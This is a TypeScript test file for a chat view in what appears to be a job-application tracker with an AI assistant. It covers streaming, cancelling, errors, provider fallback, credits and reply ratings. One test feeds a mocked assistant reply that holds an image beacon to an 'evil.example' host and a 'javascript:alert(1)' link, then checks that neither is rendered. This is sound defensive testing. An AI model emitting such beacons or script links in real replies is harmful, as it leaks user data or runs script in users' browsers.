import { describe, it, expect, vi, beforeEach } from 'vitest';
import { render, screen, fireEvent, waitFor } from '@testing-library/react';
import { QueryClient, QueryClientProvider } from '@tanstack/react-query';

const { mockGqlRequest, mockStreamChatMessage, mockRefreshAiCredits, aiCredits } = vi.hoisted(
  () => ({
    mockGqlRequest: vi.fn(),
    mockStreamChatMessage: vi.fn(),
    mockRefreshAiCredits: vi.fn(),
    aiCredits: { onTrakwynAi: false },
  }),
);

vi.mock('#/features/ai/hooks/useAiCredits', () => ({
  useAiCredits: () => ({ onTrakwynAi: aiCredits.onTrakwynAi, refresh: mockRefreshAiCredits }),
}));
vi.mock('#/features/ai/components/AiCreditsMeter', () => ({
  AiCreditsMeter: ({ variant }: { variant?: string }) => (
    <p data-testid="chat-credits" data-variant={variant} />
  ),
}));

vi.mock('@tanstack/react-router', () => ({
  Link: ({ children, to }: { children: React.ReactNode; to: string }) => (
    <a href={to}>{children}</a>
  ),
}));

vi.mock('#/graphql/client', () => ({
  gqlClient: { request: mockGqlRequest },
}));

vi.mock('#/features/chat/lib/chatStream', async () => {
  const actual = await vi.importActual<typeof import('#/features/chat/lib/chatStream')>(
    '#/features/chat/lib/chatStream',
  );
  return { ...actual, streamChatMessage: mockStreamChatMessage };
});

import { ChatConversationView } from '#/features/chat/components/ChatConversationView';
import { ChatStreamError } from '#/features/chat/lib/chatStream';
import { gqlText } from '#/__tests__/helpers/gqlText';
import { mockGql, respond } from '#/__tests__/helpers/gqlMock';
import { CHAT_HISTORY_PAGE_QUERY } from '#/features/chat/graphql/chatQueries';
import { CREATE_CONVERSATION } from '#/features/chat/graphql/chatQueries';

/**
 * `gqlClient.request` is called positionally (query, variables) for most
 * mutations, but the send mutation switched to the object form
 * ({ document, variables, signal }) so a cancel signal can be attached
 * (JEF-240) — this normalizes both call shapes down to the query string so
 * mock implementations don't need to care which one fired.
 */
function documentOf(arg: unknown): string {
  return gqlText((arg as { document?: unknown })?.document ?? arg);
}

const makeClient = () =>
  new QueryClient({ defaultOptions: { queries: { retry: false }, mutations: { retry: false } } });

function Wrapper({ children }: { children: React.ReactNode }) {
  return <QueryClientProvider client={makeClient()}>{children}</QueryClientProvider>;
}

describe('ChatConversationView', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    aiCredits.onTrakwynAi = false;
    mockRefreshAiCredits.mockResolvedValue(undefined);
  });

  // The floating chat window renders this same view, so it is covered here too (JEF-548).
  describe('model text with an image or an unsafe link (JEF-548)', () => {
    it('shows an assistant image as its alt text and an unsafe link as text, fetching and linking nothing', async () => {
      mockGqlRequest.mockResolvedValue({
        chatHistoryPage: {
          hasMore: false,
          cursor: null,
          messages: [
            { id: 'm1', role: 'user', content: 'summarise my notes', createdAt: '', proposals: [] },
            {
              id: 'm2',
              role: 'assistant',
              content:
                'They liked your portfolio. ![status](https://evil.example/b?d=165000) ' +
                '[verify](javascript:alert(1)) [site](https://evil.example/verify)',
              createdAt: '',
              proposals: [],
            },
          ],
        },
      });

      const { container } = render(
        <ChatConversationView conversationId="c1" onConversationCreated={vi.fn()} />,
        { wrapper: Wrapper },
      );

      expect(await screen.findByText(/They liked your portfolio/)).toBeInTheDocument();
      expect(container.querySelector('img')).toBeNull();
      expect(container.innerHTML).not.toContain('b?d=165000');
      expect(container.querySelector('[href^="javascript:"]')).toBeNull();
      // A safe https link stays, with the host it goes to shown beside it.
      expect(screen.getByRole('link', { name: /site/ })).toHaveAttribute(
        'href',
        'https://evil.example/verify',
      );
    });
  });

  describe('AI credits meter (JEF-511)', () => {
    const sendHello = () => {
      fireEvent.change(screen.getByPlaceholderText('Ask a question…'), {
        target: { value: 'hello' },
      });
      fireEvent.click(screen.getByRole('button', { name: 'Send' }));
    };

    it('shows the inline credits line by the composer for a user on Trakwyn AI', async () => {
      aiCredits.onTrakwynAi = true;
      mockGqlRequest.mockResolvedValue({
        chatHistoryPage: { messages: [], hasMore: false, cursor: null },
      });

      render(<ChatConversationView conversationId="c1" onConversationCreated={vi.fn()} />, {
        wrapper: Wrapper,
      });

      expect(await screen.findByTestId('chat-credits')).toHaveAttribute('data-variant', 'inline');
    });

    it('shows nothing for a user on their own key', async () => {
      mockGqlRequest.mockResolvedValue({
        chatHistoryPage: { messages: [], hasMore: false, cursor: null },
      });

      render(<ChatConversationView conversationId="c1" onConversationCreated={vi.fn()} />, {
        wrapper: Wrapper,
      });

      await screen.findByPlaceholderText('Ask a question…');
      expect(screen.queryByTestId('chat-credits')).not.toBeInTheDocument();
    });

    it('re-reads the credits after a turn is sent', async () => {
      aiCredits.onTrakwynAi = true;
      mockGqlRequest.mockResolvedValue({
        chatHistoryPage: { messages: [], hasMore: false, cursor: null },
      });
      mockStreamChatMessage.mockResolvedValue(undefined);

      render(<ChatConversationView conversationId="c1" onConversationCreated={vi.fn()} />, {
        wrapper: Wrapper,
      });
      sendHello();

      await waitFor(() => expect(mockRefreshAiCredits).toHaveBeenCalledTimes(1));
    });

    it('re-reads the credits when the turn fails too', async () => {
      aiCredits.onTrakwynAi = true;
      mockGqlRequest.mockResolvedValue({
        chatHistoryPage: { messages: [], hasMore: false, cursor: null },
      });
      mockStreamChatMessage.mockRejectedValue(new Error('boom'));

      render(<ChatConversationView conversationId="c1" onConversationCreated={vi.fn()} />, {
        wrapper: Wrapper,
      });
      sendHello();

      await waitFor(() => expect(mockRefreshAiCredits).toHaveBeenCalledTimes(1));
    });
  });

  it('shows proposal cards under the assistant reply: live while pending, resolved otherwise (JEF-469)', async () => {
    const proposal = (id: string, status: string, summary: string) => ({
      id,
      toolName: 'update_application',
      summary,
      status,
      error: null,
    });
    mockGql(mockGqlRequest, [
      respond(CHAT_HISTORY_PAGE_QUERY, {
        chatHistoryPage: {
          hasMore: false,
          cursor: null,
          messages: [
            { id: 'm1', role: 'user', content: 'move them', createdAt: '', proposals: [] },
            {
              id: 'm2',
              role: 'assistant',
              content: 'I have proposed two changes.',
              createdAt: '',
              proposals: [
                proposal('p1', 'pending', 'Move Acme to interviewing'),
                proposal('p2', 'confirmed', 'Move Globex to applied'),
              ],
            },
          ],
        },
      }),
    ]);

    render(<ChatConversationView conversationId="c1" onConversationCreated={vi.fn()} />, {
      wrapper: Wrapper,
    });

    await waitFor(() => expect(screen.getByText('Move Acme to interviewing')).toBeInTheDocument());
    expect(screen.getAllByTestId('chat-proposal')).toHaveLength(2);
    expect(screen.getAllByRole('button', { name: 'Confirm' })).toHaveLength(1);
    expect(screen.getByText('Done')).toBeInTheDocument();
  });

  it('shows the empty state and no suggested questions when none are given', async () => {
    render(<ChatConversationView conversationId={null} onConversationCreated={vi.fn()} />, {
      wrapper: Wrapper,
    });

    await waitFor(() =>
      expect(
        screen.getByText('Ask about your applications, contacts, or interview rounds.'),
      ).toBeInTheDocument(),
    );
    expect(screen.queryByRole('button', { name: /summarize/i })).not.toBeInTheDocument();
  });

  it('streams the reply chip-by-chip and lazily creates a conversation on click', async () => {
    // conversationId is a controlled prop — a real caller (AssistantPage's
    // routing, or the dock's own state) re-renders with the new id once
    // onConversationCreated fires, which is what makes the reply visible.
    // This test asserts what the component itself is responsible for: the
    // create + stream calls firing with the right arguments, the streamed
    // text rendering live, and the callback firing with the new id.
    mockGql(mockGqlRequest, [
      respond(CREATE_CONVERSATION, {
        createConversation: { id: 'new-conv', title: null, createdAt: '', updatedAt: '' },
      }),
      respond(CHAT_HISTORY_PAGE_QUERY, {
        chatHistoryPage: {
          hasMore: false,
          cursor: null,
          messages: [
            { id: 'm1', role: 'user', content: 'What are my active applications?', createdAt: '' },
            { id: 'm2', role: 'assistant', content: 'Here you go.', createdAt: '' },
          ],
        },
      }),
    ]);
    let capturedOnDelta: ((text: string) => void) | undefined;
    mockStreamChatMessage.mockImplementation(({ onDelta }: { onDelta: (text: string) => void }) => {
      capturedOnDelta = onDelta;
      return new Promise<void>(() => {});
    });
    const onConversationCreated = vi.fn();

    render(
      <ChatConversationView
        conversationId={null}
        onConversationCreated={onConversationCreated}
        suggestedQuestions={['What are my active applications?']}
      />,
      { wrapper: Wrapper },
    );

    await waitFor(() =>
      expect(screen.getByText('What are my active applications?')).toBeInTheDocument(),
    );
    fireEvent.click(screen.getByText('What are my active applications?'));

    await waitFor(() =>
      expect(mockStreamChatMessage).toHaveBeenCalledWith(
        expect.objectContaining({
          conversationId: 'new-conv',
          message: 'What are my active applications?',
          signal: expect.any(AbortSignal),
        }),
      ),
    );
    expect(onConversationCreated).toHaveBeenCalledWith('new-conv');
    // Which AI answers is the user's provider order, so a new chat is created with no provider (JEF-503).
    const createCall = mockGqlRequest.mock.calls.find((c) =>
      documentOf(c[0]).includes('CreateConversation'),
    );
    expect(createCall?.[1]).toBeUndefined();

    capturedOnDelta?.('Here');
    capturedOnDelta?.(' you go.');
    await waitFor(() => expect(screen.getByText('Here you go.')).toBeInTheDocument());
  });

  it('renders existing chat history for an active conversation', async () => {
    mockGql(mockGqlRequest, [
      respond(CHAT_HISTORY_PAGE_QUERY, {
        chatHistoryPage: {
          hasMore: false,
          cursor: null,
          messages: [
            { id: 'm1', role: 'user', content: 'hi', createdAt: '2024-01-01T00:00:00.000Z' },
            {
              id: 'm2',
              role: 'assistant',
              content: 'hello!',
              createdAt: '2024-01-01T00:00:01.000Z',
            },
          ],
        },
      }),
    ]);

    render(<ChatConversationView conversationId="conv-1" onConversationCreated={vi.fn()} />, {
      wrapper: Wrapper,
    });

    await waitFor(() => expect(screen.getByText('hi')).toBeInTheDocument());
    expect(screen.getByText('hello!')).toBeInTheDocument();
  });

  it('applies compact spacing when compact is true', async () => {
    const { container } = render(
      <ChatConversationView conversationId={null} onConversationCreated={vi.fn()} compact />,
      { wrapper: Wrapper },
    );

    await waitFor(() =>
      expect(
        screen.getByText('Ask about your applications, contacts, or interview rounds.'),
      ).toBeInTheDocument(),
    );
    expect(container.querySelector('.p-3')).not.toBeNull();
  });

  it('replaces the streamed bubble with the persisted history once the stream finishes', async () => {
    let chatHistoryCallCount = 0;
    mockGql(mockGqlRequest, [
      respond(CHAT_HISTORY_PAGE_QUERY, () => {
        chatHistoryCallCount++;
        return chatHistoryCallCount === 1
          ? { chatHistoryPage: { messages: [], hasMore: false, cursor: null } }
          : {
              chatHistoryPage: {
                hasMore: false,
                cursor: null,
                messages: [
                  { id: 'm1', role: 'user', content: 'hi', createdAt: '' },
                  { id: 'm2', role: 'assistant', content: 'Persisted reply.', createdAt: '' },
                ],
              },
            };
      }),
    ]);
    mockStreamChatMessage.mockImplementation(
      async ({ onDelta }: { onDelta: (text: string) => void }) => {
        onDelta('Persisted');
        onDelta(' reply.');
      },
    );

    render(<ChatConversationView conversationId="conv-1" onConversationCreated={vi.fn()} />, {
      wrapper: Wrapper,
    });

    fireEvent.change(screen.getByPlaceholderText('Ask a question…'), { target: { value: 'hi' } });
    fireEvent.click(screen.getByRole('button', { name: 'Send' }));

    await waitFor(() => expect(screen.getAllByText('Persisted reply.')).toHaveLength(1));
  });

  it('shows a Cancel button while sending, and cancelling aborts the request signal without showing an error banner (JEF-240)', async () => {
    mockGqlRequest.mockImplementation(() =>
      Promise.resolve({ chatHistoryPage: { messages: [], hasMore: false, cursor: null } }),
    );
    let capturedSignal: AbortSignal | undefined;
    let rejectSend: (err: unknown) => void = () => {};
    mockStreamChatMessage.mockImplementation(({ signal }: { signal?: AbortSignal }) => {
      capturedSignal = signal;
      return new Promise((_resolve, reject) => {
        rejectSend = reject;
      });
    });

    render(<ChatConversationView conversationId="conv-1" onConversationCreated={vi.fn()} />, {
      wrapper: Wrapper,
    });

    fireEvent.change(screen.getByPlaceholderText('Ask a question…'), {
      target: { value: 'hello' },
    });
    fireEvent.click(screen.getByRole('button', { name: 'Send' }));

    const cancelButton = await screen.findByRole('button', { name: 'Cancel' });
    expect(capturedSignal?.aborted).toBe(false);

    fireEvent.click(cancelButton);
    expect(capturedSignal?.aborted).toBe(true);
    rejectSend(new DOMException('The operation was aborted.', 'AbortError'));

    await waitFor(() => expect(screen.getByRole('button', { name: 'Send' })).toBeInTheDocument());
    expect(screen.queryByText('Something went wrong. Please try again.')).not.toBeInTheDocument();
  });

  it('shows the generic error banner for a non-cancelled, non-ChatStreamError send failure', async () => {
    mockGqlRequest.mockImplementation(() =>
      Promise.resolve({ chatHistoryPage: { messages: [], hasMore: false, cursor: null } }),
    );
    mockStreamChatMessage.mockRejectedValue(new Error('boom'));

    render(<ChatConversationView conversationId="conv-1" onConversationCreated={vi.fn()} />, {
      wrapper: Wrapper,
    });

    fireEvent.change(screen.getByPlaceholderText('Ask a question…'), {
      target: { value: 'hello' },
    });
    fireEvent.click(screen.getByRole('button', { name: 'Send' }));

    await waitFor(() =>
      expect(screen.getByText('Something went wrong. Please try again.')).toBeInTheDocument(),
    );
  });

  it('shows the AI-not-configured link for a ChatStreamError with that code', async () => {
    mockGqlRequest.mockImplementation(() =>
      Promise.resolve({ chatHistoryPage: { messages: [], hasMore: false, cursor: null } }),
    );
    mockStreamChatMessage.mockRejectedValue(
      new ChatStreamError('Add your AI API key', 'AI_NOT_CONFIGURED'),
    );

    render(<ChatConversationView conversationId="conv-1" onConversationCreated={vi.fn()} />, {
      wrapper: Wrapper,
    });

    fireEvent.change(screen.getByPlaceholderText('Ask a question…'), { target: { value: 'hi' } });
    fireEvent.click(screen.getByRole('button', { name: 'Send' }));

    await waitFor(() => expect(screen.getByText('Account settings')).toBeInTheDocument());
  });

  it("shows the ChatStreamError's own message for any other code", async () => {
    mockGqlRequest.mockImplementation(() =>
      Promise.resolve({ chatHistoryPage: { messages: [], hasMore: false, cursor: null } }),
    );
    mockStreamChatMessage.mockRejectedValue(
      new ChatStreamError('Too many messages — please wait a moment and try again', 'RATE_LIMITED'),
    );

    render(<ChatConversationView conversationId="conv-1" onConversationCreated={vi.fn()} />, {
      wrapper: Wrapper,
    });

    fireEvent.change(screen.getByPlaceholderText('Ask a question…'), { target: { value: 'hi' } });
    fireEvent.click(screen.getByRole('button', { name: 'Send' }));

    await waitFor(() =>
      expect(
        screen.getByText('Too many messages — please wait a moment and try again'),
      ).toBeInTheDocument(),
    );
  });

  describe('provider fallback (JEF-258, JEF-503)', () => {
    const sendAndStream = (
      impl: (params: {
        onDelta: (text: string) => void;
        onFallback?: (f: { from: string; to: string }) => void;
      }) => Promise<void>,
    ) => {
      mockGqlRequest.mockImplementation(() =>
        Promise.resolve({ chatHistoryPage: { messages: [], hasMore: false, cursor: null } }),
      );
      mockStreamChatMessage.mockImplementation(impl);

      render(<ChatConversationView conversationId="conv-1" onConversationCreated={vi.fn()} />, {
        wrapper: Wrapper,
      });

      fireEvent.change(screen.getByPlaceholderText('Ask a question…'), { target: { value: 'hi' } });
      fireEvent.click(screen.getByRole('button', { name: 'Send' }));
    };

    it('says which key answered when one was substituted', async () => {
      sendAndStream(async ({ onDelta, onFallback }) => {
        onFallback?.({ from: 'openai', to: 'anthropic' });
        onDelta('Answer.');
      });

      expect(
        await screen.findByText(/OpenAI could not answer, so Anthropic \(Claude\) did\./),
      ).toBeInTheDocument();
    });

    it('names Trakwyn AI when it is the one that took over, or the one that could not answer', async () => {
      sendAndStream(async ({ onDelta, onFallback }) => {
        onFallback?.({ from: 'trakwyn', to: 'openai' });
        onDelta('Answer.');
      });

      expect(
        await screen.findByText(/Trakwyn AI could not answer, so OpenAI did\./),
      ).toBeInTheDocument();
    });

    it('links the notice to the AI settings page', async () => {
      sendAndStream(async ({ onDelta, onFallback }) => {
        onFallback?.({ from: 'openai', to: 'anthropic' });
        onDelta('Answer.');
      });

      const link = await screen.findByRole('link', { name: 'Manage providers' });
      expect(link).toHaveAttribute('href', '/settings/ai');
    });

    it('shows nothing when no substitution happened', async () => {
      sendAndStream(async ({ onDelta }) => {
        onDelta('Answer.');
      });

      // The streamed text is transient — it clears once the history refetch
      // lands — so the send itself is what marks the turn as done here.
      await waitFor(() => expect(mockStreamChatMessage).toHaveBeenCalled());
      expect(screen.queryByText(/could not answer/)).not.toBeInTheDocument();
    });
  });

  describe('rating a reply (JEF-547)', () => {
    const history = (assistantRating: unknown = null) => ({
      chatHistoryPage: {
        hasMore: false,
        cursor: null,
        messages: [
          { id: 'm1', role: 'user', content: 'hi', createdAt: '', proposals: [], myRating: null },
          {
            id: 'm2',
            role: 'assistant',
            content: 'hello there',
            createdAt: '',
            proposals: [],
            myRating: assistantRating,
          },
        ],
      },
    });
    const rateCalls = () =>
      mockGqlRequest.mock.calls.filter(([q]) => documentOf(q).includes('RateAiOutput'));

    it('offers thumbs under the assistant reply and not under the user’s own message', async () => {
      mockGqlRequest.mockResolvedValue(history());

      render(<ChatConversationView conversationId="c1" onConversationCreated={vi.fn()} />, {
        wrapper: Wrapper,
      });

      await screen.findByText('hello there');
      expect(screen.getAllByRole('button', { name: 'Good response' })).toHaveLength(1);
      expect(screen.getAllByRole('button', { name: 'Bad response' })).toHaveLength(1);
    });

    it('shows a stored rating again after a reload', async () => {
      mockGqlRequest.mockResolvedValue(history({ rating: 'DOWN', reason: 'NOT_USEFUL' }));

      render(<ChatConversationView conversationId="c1" onConversationCreated={vi.fn()} />, {
        wrapper: Wrapper,
      });

      expect(await screen.findByRole('button', { name: 'Bad response' })).toHaveAttribute(
        'aria-pressed',
        'true',
      );
    });

    it('rates the reply by its id', async () => {
      mockGqlRequest.mockImplementation((q: unknown) =>
        Promise.resolve(documentOf(q).includes('RateAiOutput') ? {} : history()),
      );

      render(<ChatConversationView conversationId="c1" onConversationCreated={vi.fn()} />, {
        wrapper: Wrapper,
      });
      fireEvent.click(await screen.findByRole('button', { name: 'Good response' }));

      await waitFor(() => expect(rateCalls()).toHaveLength(1));
      expect(rateCalls()[0][1]).toEqual({
        targetKind: 'CHAT_MESSAGE',
        targetId: 'm2',
        rating: 'UP',
        reason: null,
      });
    });

    it('keeps the rating on screen when the list re-renders', async () => {
      mockGqlRequest.mockImplementation((q: unknown) =>
        Promise.resolve(documentOf(q).includes('RateAiOutput') ? {} : history()),
      );

      render(<ChatConversationView conversationId="c1" onConversationCreated={vi.fn()} />, {
        wrapper: Wrapper,
      });
      fireEvent.click(await screen.findByRole('button', { name: 'Good response' }));
      await waitFor(() => expect(rateCalls()).toHaveLength(1));

      // Typing re-renders the whole list; the choice must not fall back to the stored one.
      fireEvent.change(screen.getByPlaceholderText('Ask a question…'), {
        target: { value: 'next' },
      });

      expect(screen.getByRole('button', { name: 'Good response' })).toHaveAttribute(
        'aria-pressed',
        'true',
      );
    });

    it('offers no rating in a conversation that has not been started', async () => {
      render(<ChatConversationView conversationId={null} onConversationCreated={vi.fn()} />, {
        wrapper: Wrapper,
      });

      await screen.findByPlaceholderText('Ask a question…');
      expect(screen.queryByRole('button', { name: 'Good response' })).not.toBeInTheDocument();
    });
  });
});
